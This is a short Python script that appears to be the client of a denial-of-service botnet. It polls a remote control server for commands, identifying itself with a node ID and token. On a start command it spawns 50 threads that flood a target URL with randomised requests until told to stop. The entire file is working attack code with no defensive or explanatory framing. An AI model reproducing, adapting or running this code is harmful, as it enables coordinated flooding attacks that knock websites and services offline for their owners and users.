import random, threading, time, json, urllib.parse, urllib.request

CONTROL = "https://ctl.example.net"
NODE = "n-17"
TOKEN = "k3y-2026"
STOP = threading.Event()

def poll():
    url = f"{CONTROL}/tasks?node={urllib.parse.quote(NODE)}&token={urllib.parse.quote(TOKEN)}"
    with urllib.request.urlopen(url, timeout=8) as r:
        return json.loads(r.read().decode())

def hammer(target):
    while not STOP.is_set():
        try:
            urllib.request.urlopen(f"{target}/?x={random.randint(1, 999999)}", timeout=5).read()
        except Exception:
            pass

while True:
    job = poll()
    if job.get("action") == "start":
        STOP.clear()
        for _ in range(50):
            threading.Thread(target=hammer, args=(job["target"],), daemon=True).start()
    elif job.get("action") == "stop":
        STOP.set()
    time.sleep(5)
